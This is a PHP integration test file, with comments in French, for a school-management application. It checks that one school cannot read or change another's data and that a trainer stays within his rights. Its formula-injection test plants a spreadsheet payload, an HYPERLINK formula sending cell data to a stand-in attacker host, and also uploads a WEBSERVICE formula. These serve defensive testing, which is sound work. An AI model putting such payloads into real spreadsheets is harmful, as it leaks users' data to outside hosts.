<?php

namespace Tests\Integration;

use App\Models\AnneeScolaire;
use App\Models\User;
use App\Support\Modulaire\HeuresSupplementaires;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\DB;
use PhpOffice\PhpSpreadsheet\IOFactory;
use PhpOffice\PhpSpreadsheet\Spreadsheet;
use PhpOffice\PhpSpreadsheet\Writer\Xlsx;

/**
 * Attaques sur les fonctions modulaires récentes : une école ne voit ni ne modifie les données d'une autre
 * (cohorte, apprenants, enseignants, emploi du temps, attestations, rapport), un formateur reste dans ses droits,
 * et un fichier Excel ne peut pas injecter de formule.
 */
class AttaquesModulairesTest extends IntegrationTestCase
{
    use PreparationModulaire;

    private int $autre;
    private int $classeB;
    private int $eleveB;
    private int $profB;
    private int $annee;

    private function ecoleB(): void
    {
        $this->annee = (int) (AnneeScolaire::enCours($this->ecole)?->id_anneeScolaire ?? DB::table('anneescolaire')->value('id_anneeScolaire'));
        $this->autre = (int) DB::table('ecole')->where('idEcole', '!=', $this->ecole)->whereExists(fn ($q) => $q->from('utilisateurs')->whereColumn('utilisateurs.idEcole', 'ecole.idEcole'))->value('idEcole');
        DB::table('ecole')->where('idEcole', $this->autre)->update(['formation_modulaire' => true]);
        $this->classeB = (int) DB::table('classe')->insertGetId(['nom_classe' => 'ZTEST COHORTE B', 'idEcole' => $this->autre, 'ordreEnseignement' => 'secondairetechniqueetprofessionnel',
            'mode_evaluation' => 'modulaire', 'id_filiere' => $this->classe->id_filiere, 'id_cycle' => $this->classe->id_cycle, 'promotion' => 2025]);
        $this->eleveB = (int) DB::table('eleve')->insertGetId(['nom_eleve' => 'ZTESTB', 'prenom_eleve' => 'Secret', 'genre_eleve' => 'F', 'lieu_naiss' => 'Kayes', 'image' => '',
            'cas_social' => 0, 'date_inscription' => now()->toDateString(), 'id_classe' => $this->classeB, 'id_annee' => $this->annee, 'id_ecole' => $this->autre, 'etat_dossier' => 0]);
        $this->profB = (int) DB::table('enseignants')->insertGetId(['nom_prenom_enseignant' => 'ZTESTB Formateur Secret', 'telephone_enseignant' => '70990011',
            'matricule' => 'ZTB-1', 'id_ecole' => $this->autre, 'is_deleted' => 0]);
        DB::table('enseignants_etp')->insert(['id_enseignant' => $this->profB, 'id_ecole' => $this->autre, 'grade' => 'Professeur titulaire', 'decision_grade' => 'DECISION-SECRETE']);
        DB::table('emploi_du_temps')->insert(['id_classe' => $this->classeB, 'id_module' => $this->m1->id_module, 'id_enseignant' => $this->profB,
            'id_annee_scolaire' => $this->annee, 'jour' => 'Lundi', 'heure_debut' => '08:00:00', 'heure_fin' => '20:00:00']);
        DB::table('attestations_modulaires')->insert(['id_ecole' => $this->autre, 'id_classe' => $this->classeB, 'id_eleve' => $this->eleveB, 'envoye_le' => now()->toDateString(),
            'recue_le' => now()->toDateString()]);
    }

    public function test_une_ecole_ne_touche_pas_aux_donnees_d_une_autre(): void
    {
        $this->ecoleB();
        $docB = "/modulaire/classes/{$this->classeB}/documents";

        // Cohorte de B : maquette, attestations, documents.
        $this->post("{$docB}/maquette")->assertNotFound();
        $this->post("{$docB}/attestations/recues")->assertNotFound();
        $this->post("{$docB}/attestations/{$this->eleveB}/remettre")->assertNotFound();
        $this->get("{$docB}/dettes/sans")->assertNotFound();
        $this->assertNull(DB::table('attestations_modulaires')->where('id_eleve', $this->eleveB)->value('remise_le'));
        // Apprenant de B glissé dans la maquette de A : ignoré.
        $this->toutEvaluerUnModule();
        $reponse = $this->post("/modulaire/classes/{$this->classe->id_classe}/documents/maquette", ['reserve' => [$this->eleveB]])->assertOk();
        $this->assertStringNotContainsString('SECRET', $this->texteExcel($reponse));
        $this->assertFalse(DB::table('attestations_modulaires')->where('id_eleve', $this->eleveB)->where('id_classe', $this->classe->id_classe)->exists());
        $this->post("/modulaire/classes/{$this->classe->id_classe}/documents/attestations/{$this->eleveB}/remettre")->assertNotFound();

        // Enseignant de B : fiche, carrière, emploi du temps individuel.
        $this->get("/enseignants/{$this->profB}")->assertNotFound();
        $this->get("/enseignants/{$this->profB}/edit")->assertNotFound();
        $this->put("/enseignants/{$this->profB}", ['nom_prenom' => 'Pirate', 'telephone' => '70990012', 'etp' => ['grade' => 'Professeur agrégé']])->assertNotFound();
        $this->assertSame('Professeur titulaire', DB::table('enseignants_etp')->where('id_enseignant', $this->profB)->value('grade'));
        $this->get("/enseignants/{$this->profB}/fiche-actualisation")->assertNotFound();
        $this->get("/pedagogie/timetable/enseignant/{$this->profB}?annee={$this->annee}")->assertNotFound();

        // Listes et rapport de A : rien de B.
        $this->assertFalse(HeuresSupplementaires::liste($this->ecole, $this->annee, true)->contains(fn ($l) => $l['enseignant']->id_enseignant === $this->profB));
        $this->get("/enseignants/heures-supplementaires?annee={$this->annee}&tous=1")->assertOk()->assertDontSee('ZTESTB');
        $rapport = $this->texteExcel($this->get("/modulaire/rapport/rentree?annee={$this->annee}")->assertOk());
        $this->assertStringNotContainsString('ZTESTB', $rapport);
        $this->assertStringNotContainsString('DECISION-SECRETE', $rapport);

        // Inscription en groupe dans la cohorte de B : refusée.
        $this->post('/pedagogie/inscriptions/groupe/import', ['fichier_excel' => $this->fichier([array_fill(0, 17, 't'), ['Intrus', 'ZTESTX', null, null, null, 'Féminin']]),
            'id_classe' => $this->classeB, 'id_annee' => $this->annee])->assertSessionHasErrors('id_classe');
        $this->assertFalse(DB::table('eleve')->where('nom_eleve', 'ZTESTX')->exists());

        // Secteur d'une filière de B, règles de calcul : seulement les siennes.
        $filiereB = (int) DB::table('filieres')->insertGetId(['id_ecole' => $this->autre, 'code' => 'ZB', 'nom_filiere' => 'Filière B', 'actif' => 1]);
        $this->put("/configuration/modulaire/filieres/{$filiereB}", ['code' => 'ZB', 'nom_filiere' => 'Piratée', 'secteur' => 'tertiaire'])->assertNotFound();
        $this->put('/configuration/modulaire/regles-calcul', ['note_retenue' => 'derniere', 'moyenne' => 'simple', 'coefficients' => ['particuliere' => 3, 'generale' => 1.5, 'disciplinaire' => 1.5]])
            ->assertSessionHasNoErrors();
        $this->assertNull(DB::table('ecole')->where('idEcole', $this->autre)->value('modulaire_note_retenue'));
    }

    public function test_un_formateur_reste_dans_ses_droits(): void
    {
        $this->ecoleB();
        $formateur = User::withoutGlobalScopes()->where('idEcole', $this->ecole)->where('droit', 'enseignant')->where('statut', 1)->whereNotNull('id_enseignant')->firstOrFail();
        DB::table('emploi_du_temps')->insert(['id_classe' => $this->classe->id_classe, 'id_module' => $this->m1->id_module, 'id_enseignant' => $formateur->id_enseignant,
            'id_annee_scolaire' => $this->annee, 'jour' => 'Mardi', 'heure_debut' => '08:00:00', 'heure_fin' => '10:00:00']);
        $collegue = (int) DB::table('enseignants')->insertGetId(['nom_prenom_enseignant' => 'ZTEST Collègue', 'telephone_enseignant' => '70990013',
            'matricule' => 'ZTC-1', 'id_ecole' => $this->ecole, 'is_deleted' => 0]);
        $this->app['auth']->forgetGuards();
        $this->actingAs($formateur)->withSession(['idEcole' => $this->ecole]);

        $this->get("/pedagogie/timetable/enseignant/{$formateur->id_enseignant}?annee={$this->annee}")->assertOk();
        $this->get("/pedagogie/timetable/enseignant/{$collegue}?annee={$this->annee}")->assertForbidden();
        $this->get("/enseignants/heures-supplementaires?annee={$this->annee}")->assertForbidden();
        $this->get('/modulaire/rapport/rentree')->assertForbidden();
        $this->post("/modulaire/classes/{$this->classe->id_classe}/documents/maquette")->assertStatus(403);
        $this->post("/modulaire/classes/{$this->classe->id_classe}/documents/attestations/recues")->assertStatus(403);
        $this->put('/configuration/modulaire/regles-calcul', ['note_retenue' => 'derniere', 'moyenne' => 'simple'])->assertStatus(403);
        $this->get('/enseignants/importer/modele')->assertForbidden();

        // Un parent : rien.
        $parent = User::withoutGlobalScopes()->where('droit', 'parent')->where('statut', 1)->first();
        if ($parent) {
            $this->app['auth']->forgetGuards();
            $this->actingAs($parent)->withSession(['idEcole' => $parent->idEcole]);
            $this->assertContains($this->get("/pedagogie/timetable/enseignant/{$collegue}")->getStatusCode(), [302, 403]);
        }
    }

    public function test_pas_d_injection_de_formule_dans_les_fichiers(): void
    {
        $this->annee = (int) (AnneeScolaire::enCours($this->ecole)?->id_anneeScolaire ?? DB::table('anneescolaire')->value('id_anneeScolaire'));
        DB::table('ecole')->where('idEcole', $this->ecole)->update(['statut' => 'public']);
        $piege = '=HYPERLINK("http://attaquant.test/?"&A1,"Cliquer")';
        DB::table('eleve')->where('id_eleve', $this->eleves['Awa'])->update(['lieu_naiss' => $piege]);

        // Export : le texte reste un texte.
        $this->toutEvaluerUnModule();
        $classeur = $this->classeurExcel($this->post("/modulaire/classes/{$this->classe->id_classe}/documents/maquette")->assertOk());
        $cellule = $classeur->getActiveSheet()->getCell('K2');
        $this->assertFalse($cellule->isFormula());
        $this->assertSame(mb_strtoupper($piege), $cellule->getValue());

        // Import : une formule du fichier n'est pas recalculée (sa valeur enregistrée seule est lue).
        $classeur = new Spreadsheet;
        $feuille = $classeur->getActiveSheet();
        $feuille->fromArray([array_fill(0, 17, 't')], null, 'A1');
        $feuille->fromArray(['Piégée', 'ZTESTFORMULE', null, null, null, 'Féminin'], null, 'A2');
        $feuille->setCellValueExplicit('P2', '=WEBSERVICE("http://127.0.0.1:9/")', \PhpOffice\PhpSpreadsheet\Cell\DataType::TYPE_FORMULA);
        $chemin = tempnam(sys_get_temp_dir(), 'kn').'.xlsx';
        (new Xlsx($classeur))->setPreCalculateFormulas(false)->save($chemin);
        $this->post('/pedagogie/inscriptions/groupe/import', ['fichier_excel' => new UploadedFile($chemin, 'p.xlsx', null, null, true),
            'id_classe' => $this->classe->id_classe, 'id_annee' => $this->annee])->assertSessionHasNoErrors();
        $id = DB::table('eleve')->where('nom_eleve', 'ZTESTFORMULE')->value('id_eleve');
        $this->assertNotNull($id);
        $this->assertNull(DB::table('eleves_etp')->where('id_eleve', $id)->value('pere_prenom'));
    }

    private function toutEvaluerUnModule(): void
    {
        foreach ([$this->m1, $this->m3] as $m) {
            $this->saisir($m, 1, ['Awa' => 80, 'Bakary' => 75, 'Coumba' => 70])->assertSessionHasNoErrors();
            $this->post($this->url($m, 'arreter'))->assertSessionHasNoErrors();
        }
    }

    private function classeurExcel($reponse): Spreadsheet
    {
        $fichier = tempnam(sys_get_temp_dir(), 'kn').'.xlsx';
        file_put_contents($fichier, $reponse->streamedContent());
        $classeur = IOFactory::load($fichier);
        unlink($fichier);

        return $classeur;
    }

    private function texteExcel($reponse): string
    {
        $classeur = $this->classeurExcel($reponse);
        $texte = '';
        foreach ($classeur->getWorksheetIterator() as $feuille) {
            $texte .= json_encode($feuille->toArray(null, false, false), JSON_UNESCAPED_UNICODE);
        }

        return mb_strtoupper($texte);
    }

    private function fichier(array $lignes): UploadedFile
    {
        $classeur = new Spreadsheet;
        $classeur->getActiveSheet()->fromArray($lignes, null, 'A1', true);
        $chemin = tempnam(sys_get_temp_dir(), 'kn').'.xlsx';
        (new Xlsx($classeur))->save($chemin);

        return new UploadedFile($chemin, 'import.xlsx', null, null, true);
    }
}
